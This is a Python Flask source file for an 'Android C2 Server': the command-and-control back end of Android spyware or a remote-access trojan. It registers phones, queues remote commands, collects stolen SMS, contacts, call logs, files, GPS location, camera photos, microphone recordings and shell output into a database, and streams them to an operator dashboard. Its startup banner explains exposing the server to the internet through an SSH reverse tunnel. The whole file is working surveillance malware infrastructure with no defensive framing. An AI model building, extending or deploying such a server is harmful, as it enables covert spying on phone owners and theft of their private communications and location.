#!/usr/bin/env python3
"""
Android C2 Server
Supports both HTTP (port 80) and HTTPS (port 443) for global access
"""

from flask import Flask, render_template, request, jsonify
from flask_socketio import SocketIO, emit
import json
import os
import base64
import sqlite3
import time
from datetime import datetime
from collections import defaultdict
import uuid

app = Flask(__name__)
app.config['SECRET_KEY'] = 'uni-c2-dashboard-secret-2026'
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='threading')

# Data storage
DATA_DIR = os.path.join(os.path.dirname(__file__), 'data')
os.makedirs(DATA_DIR, exist_ok=True)

# Active devices
active_devices = {}
device_data = defaultdict(lambda: {
    'sms': [], 'contacts': [], 'call_logs': [], 'files': [],
    'location': None, 'camera_photos': [], 'mic_recordings': [],
    'screenshots': [], 'shell_history': [], 'installed_apps': [],
    'device_info': {}, 'last_seen': None
})

pending_commands = defaultdict(list)

# Initialize SQLite DB
def init_db():
    db_path = os.path.join(DATA_DIR, 'c2_data.db')
    conn = sqlite3.connect(db_path, check_same_thread=False)
    c = conn.cursor()
    c.execute("""CREATE TABLE IF NOT EXISTS devices (
        device_id TEXT PRIMARY KEY, first_seen TEXT, last_seen TEXT,
        device_info TEXT, ip_address TEXT)""")
    c.execute("""CREATE TABLE IF NOT EXISTS locations (
        id INTEGER PRIMARY KEY AUTOINCREMENT, device_id TEXT, lat REAL,
        lng REAL, accuracy REAL, speed REAL, timestamp TEXT)""")
    c.execute("""CREATE TABLE IF NOT EXISTS sms (
        id INTEGER PRIMARY KEY AUTOINCREMENT, device_id TEXT,
        address TEXT, body TEXT, date TEXT, type TEXT)""")
    c.execute("""CREATE TABLE IF NOT EXISTS contacts (
        id INTEGER PRIMARY KEY AUTOINCREMENT, device_id TEXT,
        name TEXT, phone TEXT, email TEXT)""")
    c.execute("""CREATE TABLE IF NOT EXISTS call_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT, device_id TEXT,
        number TEXT, duration INTEGER, type TEXT, date TEXT)""")
    c.execute("""CREATE TABLE IF NOT EXISTS shell_history (
        id INTEGER PRIMARY KEY AUTOINCREMENT, device_id TEXT,
        command TEXT, output TEXT, timestamp TEXT)""")
    conn.commit()
    return conn

db = init_db()

@app.route('/')
def index():
    return render_template('dashboard.html')

@app.route('/api/devices')
def get_devices():
    devices = []
    for device_id, data in active_devices.items():
        devices.append({
            'device_id': device_id,
            'status': 'online' if (time.time() - data.get('last_ping', 0)) < 60 else 'offline',
            'last_seen': data.get('last_seen'),
            'device_info': device_data[device_id]['device_info'],
            'location': device_data[device_id]['location']
        })
    return jsonify({'devices': devices})

@app.route('/api/device/<device_id>/sms')
def get_sms(device_id):
    return jsonify({'sms': device_data[device_id]['sms']})

@app.route('/api/device/<device_id>/contacts')
def get_contacts(device_id):
    return jsonify({'contacts': device_data[device_id]['contacts']})

@app.route('/api/device/<device_id>/call_logs')
def get_call_logs(device_id):
    return jsonify({'call_logs': device_data[device_id]['call_logs']})

@app.route('/api/device/<device_id>/files')
def get_files(device_id):
    return jsonify({'files': device_data[device_id]['files']})

@app.route('/api/device/<device_id>/location')
def get_location(device_id):
    return jsonify({'location': device_data[device_id]['location']})

@app.route('/api/device/<device_id>/apps')
def get_apps(device_id):
    return jsonify({'apps': device_data[device_id]['installed_apps']})

@app.route('/api/device/<device_id>/shell_history')
def get_shell_history(device_id):
    return jsonify({'history': device_data[device_id]['shell_history']})

@app.route('/api/device/<device_id>/command', methods=['POST'])
def send_command(device_id):
    data = request.get_json()
    command = data.get('command')
    params = data.get('params', {})
    cmd_id = str(uuid.uuid4())
    pending_commands[device_id].append({
        'id': cmd_id, 'command': command, 'params': params,
        'status': 'pending', 'timestamp': datetime.now().isoformat()
    })
    socketio.emit('command_queued', {
        'device_id': device_id, 'command': command, 'cmd_id': cmd_id
    }, broadcast=True)
    return jsonify({'status': 'queued', 'cmd_id': cmd_id})

@app.route('/api/register', methods=['POST'])
def register_device():
    data = request.get_json()
    device_id = data.get('device_id', str(uuid.uuid4()))
    active_devices[device_id] = {
        'last_ping': time.time(), 'last_seen': datetime.now().isoformat(),
        'ip_address': request.remote_addr
    }
    device_data[device_id]['device_info'] = data.get('device_info', {})
    c = db.cursor()
    c.execute("""INSERT OR REPLACE INTO devices
        (device_id, first_seen, last_seen, device_info, ip_address)
        VALUES (?, COALESCE((SELECT first_seen FROM devices WHERE device_id=?), ?), ?, ?, ?)""",
        (device_id, device_id, datetime.now().isoformat(),
         datetime.now().isoformat(), json.dumps(data.get('device_info', {})),
         request.remote_addr))
    db.commit()
    socketio.emit('device_connected', {
        'device_id': device_id, 'device_info': data.get('device_info', {})
    }, broadcast=True)
    return jsonify({'status': 'registered', 'device_id': device_id})

@app.route('/api/ping', methods=['POST'])
def device_ping():
    data = request.get_json()
    device_id = data.get('device_id')
    if device_id in active_devices:
        active_devices[device_id]['last_ping'] = time.time()
        active_devices[device_id]['last_seen'] = datetime.now().isoformat()
    commands = pending_commands.get(device_id, [])
    pending_commands[device_id] = []
    return jsonify({'commands': commands})

@app.route('/api/upload/sms', methods=['POST'])
def upload_sms():
    data = request.get_json()
    device_id = data.get('device_id')
    sms_list = data.get('sms', [])
    device_data[device_id]['sms'] = sms_list
    c = db.cursor()
    c.execute('DELETE FROM sms WHERE device_id=?', (device_id,))
    for sms in sms_list:
        c.execute('INSERT INTO sms (device_id, address, body, date, type) VALUES (?, ?, ?, ?, ?)',
            (device_id, sms.get('address'), sms.get('body'), sms.get('date'), sms.get('type')))
    db.commit()
    socketio.emit('data_received', {'device_id': device_id, 'type': 'sms', 'count': len(sms_list)}, broadcast=True)
    return jsonify({'status': 'ok'})

@app.route('/api/upload/contacts', methods=['POST'])
def upload_contacts():
    data = request.get_json()
    device_id = data.get('device_id')
    contacts = data.get('contacts', [])
    device_data[device_id]['contacts'] = contacts
    c = db.cursor()
    c.execute('DELETE FROM contacts WHERE device_id=?', (device_id,))
    for contact in contacts:
        c.execute('INSERT INTO contacts (device_id, name, phone, email) VALUES (?, ?, ?, ?)',
            (device_id, contact.get('name'), contact.get('phone'), contact.get('email')))
    db.commit()
    socketio.emit('data_received', {'device_id': device_id, 'type': 'contacts', 'count': len(contacts)}, broadcast=True)
    return jsonify({'status': 'ok'})

@app.route('/api/upload/call_logs', methods=['POST'])
def upload_call_logs():
    data = request.get_json()
    device_id = data.get('device_id')
    logs = data.get('call_logs', [])
    device_data[device_id]['call_logs'] = logs
    c = db.cursor()
    c.execute('DELETE FROM call_logs WHERE device_id=?', (device_id,))
    for log in logs:
        c.execute('INSERT INTO call_logs (device_id, number, duration, type, date) VALUES (?, ?, ?, ?, ?)',
            (device_id, log.get('number'), log.get('duration'), log.get('type'), log.get('date')))
    db.commit()
    socketio.emit('data_received', {'device_id': device_id, 'type': 'call_logs', 'count': len(logs)}, broadcast=True)
    return jsonify({'status': 'ok'})

@app.route('/api/upload/location', methods=['POST'])
def upload_location():
    data = request.get_json()
    device_id = data.get('device_id')
    location = {
        'lat': data.get('lat'), 'lng': data.get('lng'),
        'accuracy': data.get('accuracy'), 'speed': data.get('speed'),
        'timestamp': data.get('timestamp'),
        'time': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    }
    device_data[device_id]['location'] = location
    c = db.cursor()
    c.execute('INSERT INTO locations (device_id, lat, lng, accuracy, speed, timestamp) VALUES (?, ?, ?, ?, ?, ?)',
        (device_id, location['lat'], location['lng'], location['accuracy'],
         location['speed'], location['time']))
    db.commit()
    socketio.emit('location_update', {'device_id': device_id, **location}, broadcast=True)
    return jsonify({'status': 'ok'})

@app.route('/api/upload/files', methods=['POST'])
def upload_files():
    data = request.get_json()
    device_id = data.get('device_id')
    files = data.get('files', [])
    device_data[device_id]['files'] = files
    socketio.emit('data_received', {'device_id': device_id, 'type': 'files', 'count': len(files)}, broadcast=True)
    return jsonify({'status': 'ok'})

@app.route('/api/upload/apps', methods=['POST'])
def upload_apps():
    data = request.get_json()
    device_id = data.get('device_id')
    apps = data.get('apps', [])
    device_data[device_id]['installed_apps'] = apps
    socketio.emit('data_received', {'device_id': device_id, 'type': 'apps', 'count': len(apps)}, broadcast=True)
    return jsonify({'status': 'ok'})

@app.route('/api/upload/shell', methods=['POST'])
def upload_shell():
    data = request.get_json()
    device_id = data.get('device_id')
    result = data.get('result', '')
    command = data.get('command', '')
    entry = {'command': command, 'output': result, 'timestamp': datetime.now().isoformat()}
    device_data[device_id]['shell_history'].append(entry)
    c = db.cursor()
    c.execute('INSERT INTO shell_history (device_id, command, output, timestamp) VALUES (?, ?, ?, ?)',
        (device_id, command, result, datetime.now().isoformat()))
    db.commit()
    socketio.emit('shell_output', {'device_id': device_id, **entry}, broadcast=True)
    return jsonify({'status': 'ok'})

@app.route('/api/upload/media', methods=['POST'])
def upload_media():
    data = request.get_json()
    device_id = data.get('device_id')
    media_type = data.get('type')
    filename = data.get('filename')
    file_data = data.get('data')
    if file_data:
        file_path = os.path.join(DATA_DIR, f"{device_id}_{media_type}_{filename}")
        with open(file_path, 'wb') as f:
            f.write(base64.b64decode(file_data))
        key = f'{media_type}_photos' if media_type == 'camera' else f'{media_type}_recordings'
        device_data[device_id][key].append({
            'filename': filename, 'path': file_path,
            'timestamp': datetime.now().isoformat()
        })
        socketio.emit('media_received', {
            'device_id': device_id, 'type': media_type, 'filename': filename
        }, broadcast=True)
    return jsonify({'status': 'ok'})

@socketio.on('connect')
def handle_connect():
    print(f'[+] Web client connected: {request.sid}')
    emit('device_list', {'devices': [
        {'device_id': did, 'status': 'online' if (time.time() - d.get('last_ping', 0)) < 60 else 'offline',
         'last_seen': d.get('last_seen'), 'device_info': device_data[did]['device_info']}
        for did, d in active_devices.items()
    ]})

@socketio.on('disconnect')
def handle_disconnect():
    print(f'[-] Web client disconnected: {request.sid}')

if __name__ == '__main__':
    import sys
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8080

    print("=" * 70)
    print("ANDROID C2 SERVER")
    print("=" * 70)
    print(f"Dashboard: http://localhost:{port}")
    print("=" * 70)
    print("Features: SMS dump, Contacts, Call logs, File browser,")
    print("          Camera, Mic, Location, Shell, Installed apps")
    print("=" * 70)
    print("")
    print("GLOBAL ACCESS OPTIONS:")
    print("  1. Same WiFi: Use your local IP (e.g., http://192.168.0.183)")
    print("  2. Different WiFi: Use localhost.run tunnel:")
    print("     ssh -R 80:localhost:" + str(port) + " nokey@localhost.run")
    print("  3. Port 443 (HTTPS): sudo python3 app.py 443")
    print("=" * 70)

    socketio.run(app, host="0.0.0.0", port=port, debug=False, allow_unsafe_werkzeug=True)
